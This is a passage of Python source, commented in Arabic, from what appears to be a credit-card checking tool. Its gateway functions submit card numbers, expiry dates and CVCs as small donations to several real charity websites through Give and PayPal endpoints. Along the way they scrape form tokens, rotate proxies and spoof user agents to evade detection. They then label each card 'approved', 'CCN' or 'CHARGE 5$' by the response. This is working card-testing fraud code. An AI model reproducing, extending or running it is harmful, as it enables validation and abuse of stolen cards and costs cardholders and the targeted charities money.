                    'type': 'SINGLE_SELECTION_DROPDOWN',
                    'required': True,
                    'answers': ['No'],
                    'global': True,
                    'inputType': 'global',
                },
            ],
            'elementID': '0c2e534d-f151-46a7-a8b4-4d383e695032',
            'anonymous': False,
            'color': '#f5a623',
            'funds': [],
            'promoCode': '',
            'salesforceCampaignID': '7011C000000Fw36QAC',
            'schedulePayment': {
                'ONE_TIME_General_1_Give Relief and Restore Dignity': {
                    'amount': amount,
                    'fund': 'General',
                    'frequency': 'ONE_TIME',
                    'fundraiser': 'Give Relief and Restore Dignity',
                    'quantity': 1,
                    'timePicker': 'one-time',
                    'showComponent': False,
                    'aggregate': None,
                    'timeValue': None,
                },
            },
            'timezone': 'Africa/Cairo',
            'formUserTimezone': None,
            'products': [],
            'thing': thing,  # قيمة محدثة تلقائياً
            'utmTags': {'utmSource': '', 'utmMedium': '', 'utmCampaign': '', 'utmContent': '', 'utmTerm': ''},
            'mappedData': {},
            'captchaToken': None,
            'dedicationType': '',
            'dedicationName': '',
            'dedicationMessage': '',
        }

        try:
            response = session.post(
                'https://w5vx3lwxhb.execute-api.us-east-2.amazonaws.com/checkout/card',
                headers=headers_charity,
                json=json_data,
                timeout=30
            )

            # تحليل الرد - خاص ببوابة mejor CHARGE 5 فقط
            response_text = response.text
            response_lower = response_text.lower()
            
            # محاولة تحليل JSON إذا كان موجوداً
            try:
                response_json = response.json()
                
                # التحقق من وجود رسالة "Payment Declined" مع state = "FAILED"
                if response_json.get('message') == "Payment Declined. Try another method." and response_json.get('state') == "FAILED":
                    return {
                        'status': 'approved',
                        'message': 'Insufficient Funds ❎',
                        'result_type': 'INSUFFICIENT_FUNDS',
                        'card_info': card_info,
                        'proxy_ip': get_current_proxy_ip()
                    }
                
                # التحقق من وجود OTP في JSON
                if response_json.get('requires_action') or response_json.get('next_action') == 'use_stripe_sdk':
                    return {
                        'status': 'approved',
                        'message': 'OTP Required 🔑',
                        'result_type': 'OTP',
                        'card_info': card_info,
                        'proxy_ip': get_current_proxy_ip()
                    }
                
                # التحقق من وجود رسالة خطأ
                if response_json.get('error'):
                    error_msg = response_json['error'].get('message', '').lower()
                    if 'insufficient funds' in error_msg:
                        return {
                            'status': 'approved',
                            'message': 'Insufficient Funds ❎',
                            'result_type': 'INSUFFICIENT_FUNDS',
                            'card_info': card_info,
                            'proxy_ip': get_current_proxy_ip()
                        }
                    elif 'security code' in error_msg or 'cvc' in error_msg:
                        return {
                            'status': 'approved',
                            'message': 'CCN ❎',
                            'result_type': 'CCN',
                            'card_info': card_info,
                            'proxy_ip': get_current_proxy_ip()
                        }
                    elif 'expired' in error_msg:
                        return {
                            'status': 'approved',
                            'message': 'EXPIRED CARD ❎',
                            'result_type': 'EXPIRED',
                            'card_info': card_info,
                            'proxy_ip': get_current_proxy_ip()
                        }
                    elif 'declined' in error_msg:
                        return {
                            'status': 'declined',
                            'message': 'Transaction Declined ❌',
                            'result_type': 'DECLINED',
                            'card_info': card_info,
                            'proxy_ip': get_current_proxy_ip()
                        }
                
                # التحقق من نجاح العملية
                if response_json.get('success') or response_json.get('status') == 'succeeded':
                    if 'stripechargeid' in response_lower or 'stripeintentid' in response_lower:
                        return {
                            'status': 'approved',
                            'message': 'CHARGE 5$ 💸 🔥',
                            'result_type': 'CHARGE',
                            'card_info': card_info,
                            'proxy_ip': get_current_proxy_ip()
                        }
                
            except:
                pass  # ليس JSON صالح، نكمل التحليل النصي
            
            # التحقق من وجود OTP في النص
            if 'requires_action' in response_lower or '3d_secure' in response_lower or 'redirect' in response_lower:
                return {
                    'status': 'approved',
                    'message': 'OTP Required 🔑',
                    'result_type': 'OTP',
                    'card_info': card_info,
                    'proxy_ip': get_current_proxy_ip()
                }
            
            # التحقق من وجود stripechargeid (تم الشحن فعلاً)
            if 'stripechargeid' in response_lower or 'stripeintentid' in response_lower:
                if 'success' in response_lower or 'succeeded' in response_lower:
                    return {
                        'status': 'approved',
                        'message': 'CHARGE 5$ 💸 🔥',
                        'result_type': 'CHARGE',
                        'card_info': card_info,
                        'proxy_ip': get_current_proxy_ip()
                    }
            
            # التحقق من رسائل الخطأ المعروفة
            if 'your card number is incorrect' in response_lower:
                return {
                    'status': 'declined',
                    'message': 'Your card number is incorrect',
                    'result_type': 'DECLINED',
                    'card_info': card_info,
                    'proxy_ip': get_current_proxy_ip()
                }
            
            if 'your card was declined' in response_lower:
                return {
                    'status': 'declined',
                    'message': 'Your card was declined',
                    'result_type': 'DECLINED',
                    'card_info': card_info,
                    'proxy_ip': get_current_proxy_ip()
                }
            
            # التحقق من رسالة "Payment Declined" (Insufficient Funds)
            if 'payment declined' in response_lower:
                return {
                    'status': 'approved',
                    'message': 'Insufficient Funds ❎',
                    'result_type': 'INSUFFICIENT_FUNDS',
                    'card_info': card_info,
                    'proxy_ip': get_current_proxy_ip()
                }
            
            if 'insufficient funds' in response_lower:
                return {
                    'status': 'approved',
                    'message': 'Insufficient Funds ❎',
                    'result_type': 'INSUFFICIENT_FUNDS',
                    'card_info': card_info,
                    'proxy_ip': get_current_proxy_ip()
                }
            
            if 'security code' in response_lower or 'cvc' in response_lower:
                return {
                    'status': 'approved',
                    'message': 'CCN ❎',
                    'result_type': 'CCN',
                    'card_info': card_info,
                    'proxy_ip': get_current_proxy_ip()
                }
            
            if 'expired' in response_lower:
                return {
                    'status': 'approved',
                    'message': 'EXPIRED CARD ❎',
                    'result_type': 'EXPIRED',
                    'card_info': card_info,
                    'proxy_ip': get_current_proxy_ip()
                }
            
            # التحقق من وجود success في النص
            if 'success' in response_lower or 'succeeded' in response_lower:
                return {
                    'status': 'approved',
                    'message': 'CHARGE 5$ 💸 🔥',
                    'result_type': 'CHARGE',
                    'card_info': card_info,
                    'proxy_ip': get_current_proxy_ip()
                }
            
            # إذا لم يتم التعرف على أي رد، نعتبرها Declined
            return {
                'status': 'declined',
                'message': 'Transaction Declined ❌',
                'result_type': 'DECLINED',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

        except Exception as e:
            logging.error(f"CharityStack request failed: {e}")
            return {
                'status': 'error',
                'message': f'CharityStack request failed: {str(e)}',
                'result_type': 'ERROR',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

    except Exception as e:
        logging.error(f"Error in mejorCharge1: {e}")
        return {
            'status': 'error',
            'message': f"ERROR: {str(e)}",
            'result_type': 'ERROR',
            'card_info': {},
            'proxy_ip': get_current_proxy_ip()
        }

# ==================== بوابة Helphampton مع البروكسي ====================
def gateway_helphampton(card_details_string):
    """
    Helphampton Gateway – مع البروكسي
    """
    try:
        parts = card_details_string.strip().split('|')
        if len(parts) != 4:
            return {
                'status': 'error',
                'message': 'Invalid card format. Expected NUMBER|MONTH|YEAR|CVC',
                'result_type': 'ERROR',
                'card_info': {}
            }

        card_number = parts[0].strip()
        month = parts[1].strip().zfill(2)
        year = parts[2].strip()
        cvv = parts[3].strip()

        # التحقق من BIN المحظور قبل أي شيء
        bin_number = card_number[:6]
        bin_info = get_cached_bin_info(card_number)
        card_info = {
            'scheme': bin_info['brand'],
            'type': bin_info['type'],
            'prepaid': 'N/A',
            'country_code_2_char': bin_info.get('country_code', ''),
            'country_full_name': bin_info['country_name'],
            'country_flag': bin_info['country_flag'],
            'bank_name': bin_info['bank'],
            'level': bin_info['level'],
            'bin_format': bin_info['bin_format']
        }
        
        if is_bin_blocked(bin_number):
            return {
                'status': 'declined',
                'message': 'BIN is blocked',
                'result_type': 'BLOCKED',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

        if len(year) == 2:
            year_full = f"20{year}"
            year_short = year
        elif len(year) == 4:
            year_full = year
            year_short = year[2:]
        else:
            return {'status': 'error', 'message': 'Invalid year', 'result_type': 'ERROR', 'card_info': card_info}

        session = create_session_with_proxy()
        user = user_agent_generator.get_random_user_agent()

        headers = {'user-agent': user}
        try:
            response = session.get(
                'https://helphampton.org/donations/make-a-gift/',
                headers=headers,
                timeout=30
            )
        except:
            return {'status': 'error', 'message': 'SITE_CONNECTION_ERROR', 'result_type': 'ERROR', 'card_info': card_info}

        try:
            id_form1 = re.search(r'name="give-form-id-prefix" value="(.*?)"', response.text)
            id_form2 = re.search(r'name="give-form-id" value="(.*?)"', response.text)
            nonec = re.search(r'name="give-form-hash" value="(.*?)"', response.text)
            enc = re.search(r'"data-client-token":"(.*?)"', response.text)
            
            if not all([id_form1, id_form2, nonec, enc]):
                return {'status': 'error', 'message': 'EXTRACTION_FAILED', 'result_type': 'ERROR', 'card_info': card_info}
                
            id_form1 = id_form1.group(1)
            id_form2 = id_form2.group(1)
            nonec = nonec.group(1)
            
            dec = base64.b64decode(enc.group(1)).decode('utf-8')
            au = re.search(r'"accessToken":"(.*?)"', dec)
            if not au:
                return {'status': 'error', 'message': 'TOKEN_FAILED', 'result_type': 'ERROR', 'card_info': card_info}
            au = au.group(1)
        except:
            return {'status': 'error', 'message': 'EXTRACTION_ERROR', 'result_type': 'ERROR', 'card_info': card_info}

        headers = {
            'origin': 'https://helphampton.org',
            'referer': 'https://helphampton.org/donations/make-a-gift/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'give-honeypot': '',
            'give-form-id-prefix': id_form1,
            'give-form-id': id_form2,
            'give-form-title': '',
            'give-current-url': 'https://helphampton.org/donations/make-a-gift/',
            'give-form-url': 'https://helphampton.org/donations/make-a-gift/',
            'give-form-minimum': '0.01',
            'give-form-maximum': '999999.99',
            'give-form-hash': nonec,
            'give-price-id': '3',
            'give-recurring-logged-in-only': '',
            'give-logged-in-only': '1',
            '_give_is_donation_recurring': '0',
            'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
            'give-amount': '0.50',
            'give_stripe_payment_method': '',
            'payment-mode': 'paypal-commerce',
            'give_first': 'DRGAM',
            'give_last': 'rights and',
            'give_email': 'drgam22@gmail.com',
            'card_name': 'drgam ',
            'card_exp_month': '',
            'card_exp_year': '',
            'give_action': 'purchase',
            'give-gateway': 'paypal-commerce',
            'action': 'give_process_donation',
            'give_ajax': 'true',
        }
        
        try:
            session.post(
                'https://helphampton.org/wp-admin/admin-ajax.php',
                headers=headers,
                data=data,
                timeout=30
            )
        except:
            pass

        data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://helphampton.org/donations/make-a-gift/'),
            'give-form-url': (None, 'https://helphampton.org/donations/make-a-gift/'),
            'give-form-minimum': (None, '0.01'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '0.50'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': data.content_type,
            'origin': 'https://helphampton.org',
            'referer': 'https://helphampton.org/donations/make-a-gift/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
        }
        
        try:
            response = session.post(
                'https://helphampton.org/wp-admin/admin-ajax.php',
                params={'action': 'give_paypal_commerce_create_order'},
                headers=headers,
                data=data,
                timeout=30
            )
            
            if response.status_code != 200:
                return {'status': 'error', 'message': 'ORDER_CREATE_FAILED', 'result_type': 'ERROR', 'card_info': card_info}
                
            resp_json = response.json()
            if 'data' not in resp_json or 'id' not in resp_json['data']:
                return {'status': 'error', 'message': 'ORDER_CREATE_ERROR', 'result_type': 'ERROR', 'card_info': card_info}
                
            tok = resp_json['data']['id']
            
            try:
                headers_paypal = {
                    'authority': 'api.paypal.com',
                    'accept': 'application/json',
                    'authorization': f'Bearer {au}',
                    'content-type': 'application/json',
                    'origin': 'https://helphampton.org',
                    'referer': 'https://helphampton.org/',
                    'user-agent': user,
                }

                json_confirm = {
                    'payment_source': {
                        'card': {
                            'number': card_number,
                            'expiry': f'20{year_short}-{month}',
                            'security_code': cvv,
                            'name': 'DRGAM User',
                            'attributes': {
                                'verification': {
                                    'method': 'SCA_WHEN_REQUIRED',
                                }
                            }
                        }
                    }
                }

                confirm_response = session.post(
                    f'https://api.paypal.com/v2/checkout/orders/{tok}/confirm-payment-source',
                    headers=headers_paypal,
                    json=json_confirm,
                    timeout=30
                )
                
                if confirm_response.status_code == 200:
                    confirm_json = confirm_response.json()
                    if confirm_json.get('status') == 'PAYER_ACTION_REQUIRED':
                        for link in confirm_json.get('links', []):
                            if link.get('rel') == 'payer-action':
                                try:
                                    session.get(link['href'], headers={'user-agent': user}, timeout=30)
                                except:
                                    pass
                                break
            except:
                pass
                    
        except:
            return {'status': 'error', 'message': 'ORDER_CREATE_ERROR', 'result_type': 'ERROR', 'card_info': card_info}

        data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://helphampton.org/donations/make-a-gift/'),
            'give-form-url': (None, 'https://helphampton.org/donations/make-a-gift/'),
            'give-form-minimum': (None, '0.01'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '0.50'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': data.content_type,
            'origin': 'https://helphampton.org',
            'referer': 'https://helphampton.org/donations/make-a-gift/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
        }
        
        try:
            response = session.post(
                'https://helphampton.org/wp-admin/admin-ajax.php',
                params={'action': 'give_paypal_commerce_approve_order', 'order': tok},
                headers=headers,
                data=data,
                timeout=30
            )
        except:
            return {'status': 'error', 'message': 'FINAL_REQUEST_FAILED', 'result_type': 'ERROR', 'card_info': card_info}

        return parse_paypal_response(response.text, card_info, get_current_proxy_ip())
            
    except Exception as e:
        return {
            'status': 'error',
            'message': f"ERROR: {str(e)}",
            'result_type': 'ERROR',
            'card_info': {},
            'proxy_ip': get_current_proxy_ip()
        }
        
        
# ==================== بوابة Al Hijrah Trust ====================
def mon1(ccx):
    """
    """
    try:
        parts = ccx.strip().split('|')
        if len(parts) != 4:
            return {
                'status': 'error',
                'message': 'Invalid card format. Expected NUMBER|MONTH|YEAR|CVC',
                'result_type': 'ERROR',
                'card_info': {}
            }

        card_number = parts[0].strip()
        month = parts[1].strip().zfill(2)
        year = parts[2].strip()
        cvv = parts[3].strip()

        # التحقق من BIN المحظور قبل أي شيء
        bin_number = card_number[:6]
        bin_info = get_cached_bin_info(card_number)
        card_info = {
            'scheme': bin_info['brand'],
            'type': bin_info['type'],
            'prepaid': 'N/A',
            'country_code_2_char': bin_info.get('country_code', ''),
            'country_full_name': bin_info['country_name'],
            'country_flag': bin_info['country_flag'],
            'bank_name': bin_info['bank'],
            'level': bin_info['level'],
            'bin_format': bin_info['bin_format']
        }
        
        if is_bin_blocked(bin_number):
            return {
                'status': 'declined',
                'message': 'BIN is blocked',
                'result_type': 'BLOCKED',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

        # معالجة السنة
        if len(year) == 2:
            year_full = f"20{year}"
            year_short = year
        elif len(year) == 4:
            year_full = year
            year_short = year[2:]
        else:
            return {'status': 'error', 'message': 'Invalid year', 'result_type': 'ERROR', 'card_info': card_info}

        # الحصول على بروكسي من الملف
        proxy_str = get_available_proxy()
        proxy_display = get_proxy_display_name(proxy_str) if proxy_str else DIRECT_CONNECTION_LABEL
        
        # إنشاء جلسة مع البروكسي مع نظام Failover للـ Direct IP
        try:
            session = create_session_with_proxy(proxy_str)
            user = user_agent_generator.get_random_user_agent()
            headers = {'user-agent': user}
            response = session.get(
                'https://azulenaccion.com/give-form-right-sidebar/',
                headers=headers,
                timeout=30
            )
        except Exception as e:
            # البروكسي فشل → امسحه وجرب بروكسي تاني
            if proxy_str: 
                release_proxy(proxy_str)
                remove_dead_proxy(proxy_str)
            logging.warning(f"[mon1] Proxy failed ({e}), retrying with another proxy...")
            proxy_str = get_available_proxy()
            proxy_display = get_proxy_display_name(proxy_str) if proxy_str else DIRECT_CONNECTION_LABEL
            session = create_session_with_proxy(proxy_str)
            try:
                response = session.get(
                    'https://azulenaccion.com/give-form-right-sidebar/',
                    headers={'user-agent': user_agent_generator.get_random_user_agent()},
                    timeout=30
                )
            except:
                if proxy_str: remove_dead_proxy(proxy_str)
                return {'status': 'error', 'message': 'PROXY_BLOCKED', 'result_type': 'PROXY_ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}
        # استخراج البيانات من الصفحة
        try:
            id_form1_match = re.search(r'name="give-form-id-prefix" value="(.*?)"', response.text)
            id_form2_match = re.search(r'name="give-form-id" value="(.*?)"', response.text)
            nonec_match = re.search(r'name="give-form-hash" value="(.*?)"', response.text)
            enc_match = re.search(r'"data-client-token":"(.*?)"', response.text)
            
            if not all([id_form1_match, id_form2_match, nonec_match, enc_match]):
                print(f"[{proxy_display}] mon1 EXTRACTION_FAILED - Details:")
                if not id_form1_match: print(f"[{proxy_display}] - Missing id_form1")
                if not id_form2_match: print(f"[{proxy_display}] - Missing id_form2")
                if not nonec_match: print(f"[{proxy_display}] - Missing nonec")
                if not enc_match: print(f"[{proxy_display}] - Missing enc")
                if proxy_str: release_proxy(proxy_str)
                return {'status': 'error', 'message': 'EXTRACTION_FAILED', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}
                
            id_form1 = id_form1_match.group(1)
            id_form2 = id_form2_match.group(1)
            nonec = nonec_match.group(1)
            enc = enc_match.group(1)
            
            dec = base64.b64decode(enc).decode('utf-8')
            au_match = re.search(r'"accessToken":"(.*?)"', dec)
            if not au_match:
                if proxy_str: release_proxy(proxy_str)
                return {'status': 'error', 'message': 'TOKEN_FAILED', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}
            au = au_match.group(1)
        except:
            if proxy_str: release_proxy(proxy_str)
            return {'status': 'error', 'message': 'EXTRACTION_ERROR', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}

        # الخطوة 2: إرسال الطلب الأولي
        headers = {
            'origin': 'https://azulenaccion.com',
            'referer': 'https://azulenaccion.com/give-form-right-sidebar/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
            'x-requested-with': 'XMLHttpRequest',
        }
        
        data = {
            'give-honeypot': '',
            'give-form-id-prefix': id_form1,
            'give-form-id': id_form2,
            'give-form-title': '',
            'give-current-url': 'https://azulenaccion.com/give-form-right-sidebar/',
            'give-form-url': 'https://azulenaccion.com/give-form-right-sidebar/',
            'give-form-minimum': '0.01',
            'give-form-maximum': '999999.99',
            'give-form-hash': nonec,
            'give-price-id': '3',
            'give-recurring-logged-in-only': '',
            'give-logged-in-only': '1',
            '_give_is_donation_recurring': '0',
            'give_recurring_donation_details': '{"give_recurring_option":"yes_donor"}',
            'give-amount': '1.00',
            'give_stripe_payment_method': '',
            'payment-mode': 'paypal-commerce',
            'give_first': 'DRGAM',
            'give_last': 'rights and',
            'give_email': 'drgam22@gmail.com',
            'card_name': 'drgam ',
            'card_exp_month': '',
            'card_exp_year': '',
            'give_action': 'purchase',
            'give-gateway': 'paypal-commerce',
            'action': 'give_process_donation',
            'give_ajax': 'true',
        }
        
        try:
            session.post(
                'https://azulenaccion.com/wp-admin/admin-ajax.php',
                headers=headers,
                data=data,
                timeout=30
            )
        except:
            pass

        # الخطوة 3: إنشاء الطلب مع PayPal
        multipart_data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://azulenaccion.com/give-form-right-sidebar/'),
            'give-form-url': (None, 'https://azulenaccion.com/give-form-right-sidebar/'),
            'give-form-minimum': (None, '0.01'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '1.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': multipart_data.content_type,
            'origin': 'https://azulenaccion.com',
            'referer': 'https://azulenaccion.com/give-form-right-sidebar/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
        }
        
        try:
            response = session.post(
                'https://azulenaccion.com/wp-admin/admin-ajax.php',
                params={'action': 'give_paypal_commerce_create_order'},
                headers=headers,
                data=multipart_data,
                timeout=30
            )
            
            if response.status_code != 200:
                return {'status': 'error', 'message': 'ORDER_CREATE_FAILED', 'result_type': 'ERROR', 'card_info': card_info}
                
            resp_json = response.json()
            if 'data' not in resp_json or 'id' not in resp_json['data']:
                return {'status': 'error', 'message': 'ORDER_CREATE_ERROR', 'result_type': 'ERROR', 'card_info': card_info}
                
            tok = resp_json['data']['id']
            
            # الخطوة 4: محاولة تأكيد الدفع مع PayPal
            try:
                headers_paypal = {
                    'authority': 'api.paypal.com',
                    'accept': 'application/json',
                    'authorization': f'Bearer {au}',
                    'content-type': 'application/json',
                    'origin': 'https://azulenaccion.com',
                    'referer': 'https://azulenaccion.com/',
                    'user-agent': user,
                }

                json_confirm = {
                    'payment_source': {
                        'card': {
                            'number': card_number,
                            'expiry': f'20{year_short}-{month}',
                            'security_code': cvv,
                            'name': 'DRGAM User',
                            'attributes': {
                                'verification': {
                                    'method': 'SCA_WHEN_REQUIRED',
                                }
                            }
                        }
                    }
                }

                confirm_response = session.post(
                    f'https://api.paypal.com/v2/checkout/orders/{tok}/confirm-payment-source',
                    headers=headers_paypal,
                    json=json_confirm,
                    timeout=30
                )
                
                if confirm_response.status_code == 200:
                    confirm_json = confirm_response.json()
                    if confirm_json.get('status') == 'PAYER_ACTION_REQUIRED':
                        for link in confirm_json.get('links', []):
                            if link.get('rel') == 'payer-action':
                                try:
                                    session.get(link['href'], headers={'user-agent': user}, timeout=30)
                                except:
                                    pass
                                break
            except:
                pass
                    
        except:
            return {'status': 'error', 'message': 'ORDER_CREATE_ERROR', 'result_type': 'ERROR', 'card_info': card_info}

        # الخطوة 5: إكمال الطلب مع الموقع
        multipart_data = MultipartEncoder({
            'give-honeypot': (None, ''),
            'give-form-id-prefix': (None, id_form1),
            'give-form-id': (None, id_form2),
            'give-form-title': (None, ''),
            'give-current-url': (None, 'https://azulenaccion.com/give-form-right-sidebar/'),
            'give-form-url': (None, 'https://azulenaccion.com/give-form-right-sidebar/'),
            'give-form-minimum': (None, '0.01'),
            'give-form-maximum': (None, '999999.99'),
            'give-form-hash': (None, nonec),
            'give-price-id': (None, '3'),
            'give-recurring-logged-in-only': (None, ''),
            'give-logged-in-only': (None, '1'),
            '_give_is_donation_recurring': (None, '0'),
            'give_recurring_donation_details': (None, '{"give_recurring_option":"yes_donor"}'),
            'give-amount': (None, '1.00'),
            'give_stripe_payment_method': (None, ''),
            'payment-mode': (None, 'paypal-commerce'),
            'give_first': (None, 'DRGAM'),
            'give_last': (None, 'rights and'),
            'give_email': (None, 'drgam22@gmail.com'),
            'card_name': (None, 'drgam '),
            'card_exp_month': (None, ''),
            'card_exp_year': (None, ''),
            'give-gateway': (None, 'paypal-commerce'),
        })
        
        headers = {
            'content-type': multipart_data.content_type,
            'origin': 'https://azulenaccion.com',
            'referer': 'https://azulenaccion.com/give-form-right-sidebar/',
            'user-agent': 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 Mobile Safari/537.36',
        }
        
        try:
            response = session.post(
                'https://azulenaccion.com/wp-admin/admin-ajax.php',
                params={'action': 'give_paypal_commerce_approve_order', 'order': tok},
                headers=headers,
                data=multipart_data,
                timeout=30
            )
        except:
            if proxy_str: release_proxy(proxy_str)
            return {'status': 'error', 'message': 'FINAL_REQUEST_FAILED', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}

        if proxy_str: release_proxy(proxy_str)

        return parse_paypal_response(response.text, card_info, proxy_display)
            
    except Exception as e:
        return {
            'status': 'error',
            'message': f"ERROR: {str(e)}",
            'result_type': 'ERROR',
            'card_info': {},
            'proxy_ip': get_current_proxy_ip()
        }
# ==================== بوابة Marino Good Health ====================
def mon2(ccx):
    """
    """
    try:
        parts = ccx.strip().split('|')
        if len(parts) != 4:
            return {
                'status': 'error',
                'message': 'Invalid card format. Expected NUMBER|MONTH|YEAR|CVC',
                'result_type': 'ERROR',
                'card_info': {}
            }

        card_number = parts[0].strip()
        month = parts[1].strip().zfill(2)
        year = parts[2].strip()
        cvv = parts[3].strip()

        # التحقق من BIN المحظور قبل أي شيء
        bin_number = card_number[:6]
        bin_info = get_cached_bin_info(card_number)
        card_info = {
            'scheme': bin_info['brand'],
            'type': bin_info['type'],
            'prepaid': 'N/A',
            'country_code_2_char': bin_info.get('country_code', ''),
            'country_full_name': bin_info['country_name'],
            'country_flag': bin_info['country_flag'],
            'bank_name': bin_info['bank'],
            'level': bin_info['level'],
            'bin_format': bin_info['bin_format']
        }
        
        if is_bin_blocked(bin_number):
            return {
                'status': 'declined',
                'message': 'BIN is blocked',
                'result_type': 'BLOCKED',
                'card_info': card_info,
                'proxy_ip': get_current_proxy_ip()
            }

        # معالجة السنة
        if len(year) == 2:
            year_full = f"20{year}"
            year_short = year
        elif len(year) == 4:
            year_full = year
            year_short = year[2:]
        else:
            return {'status': 'error', 'message': 'Invalid year', 'result_type': 'ERROR', 'card_info': card_info}

        # الحصول على بروكسي من الملف مع نظام Retry لضمان عدم التحويل للـ Direct إلا للضرورة
        proxy_str = None
        session = None
        response = None
        
        for attempt in range(3):
            proxy_str = get_available_proxy(ip_only=True)
            proxy_display = get_proxy_display_name(proxy_str) if proxy_str else DIRECT_CONNECTION_LABEL
            try:
                session = create_session_with_proxy(proxy_str)
                user = user_agent_generator.get_random_user_agent()
                response = session.get('https://www.sustaininghopeintl.org/donate/', headers={'user-agent': user}, timeout=30)
                if response.status_code == 200: break
            except Exception as e:
                if proxy_str: release_proxy(proxy_str)
                if attempt == 2: # آخر محاولة، نستخدم Direct IP
                    proxy_str = None
                    proxy_display = DIRECT_CONNECTION_LABEL
                    session = create_session_with_proxy(None)
                    try:
                        response = session.get('https://www.sustaininghopeintl.org/donate/', headers={'user-agent': user_agent_generator.get_random_user_agent()}, timeout=30)
                    except:
                        return {'status': 'error', 'message': 'SITE_CONNECTION_ERROR', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}
                time.sleep(1)

        # استخراج البيانات من الصفحة
        try:
            id_form1_match = re.search(r'name="give-form-id-prefix" value="(.*?)"', response.text)
            id_form2_match = re.search(r'name="give-form-id" value="(.*?)"', response.text)
            nonec_match = re.search(r'name="give-form-hash" value="(.*?)"', response.text)
            enc_match = re.search(r'"data-client-token":"(.*?)"', response.text)
            
            if not all([id_form1_match, id_form2_match, nonec_match, enc_match]):
                print(f"[{proxy_display}] mon1 EXTRACTION_FAILED - Details:")
                if not id_form1_match: print(f"[{proxy_display}] - Missing id_form1")
                if not id_form2_match: print(f"[{proxy_display}] - Missing id_form2")
                if not nonec_match: print(f"[{proxy_display}] - Missing nonec")
                if not enc_match: print(f"[{proxy_display}] - Missing enc")
                if proxy_str: release_proxy(proxy_str)
                return {'status': 'error', 'message': 'EXTRACTION_FAILED', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}
                
            id_form1 = id_form1_match.group(1)
            id_form2 = id_form2_match.group(1)
            nonec = nonec_match.group(1)
            enc = enc_match.group(1)
            
            dec = base64.b64decode(enc).decode('utf-8')
            au_match = re.search(r'"accessToken":"(.*?)"', dec)
            if not au_match:
                if proxy_str: release_proxy(proxy_str)
                return {'status': 'error', 'message': 'TOKEN_FAILED', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}
            au = au_match.group(1)
        except:
            if proxy_str: release_proxy(proxy_str)
            return {'status': 'error', 'message': 'EXTRACTION_ERROR', 'result_type': 'ERROR', 'card_info': card_info, 'proxy_ip': proxy_display}

        # الخطوة 2: إرسال الطلب الأولي
        headers = {
            'origin': 'https://www.sustaininghopeintl.org/',
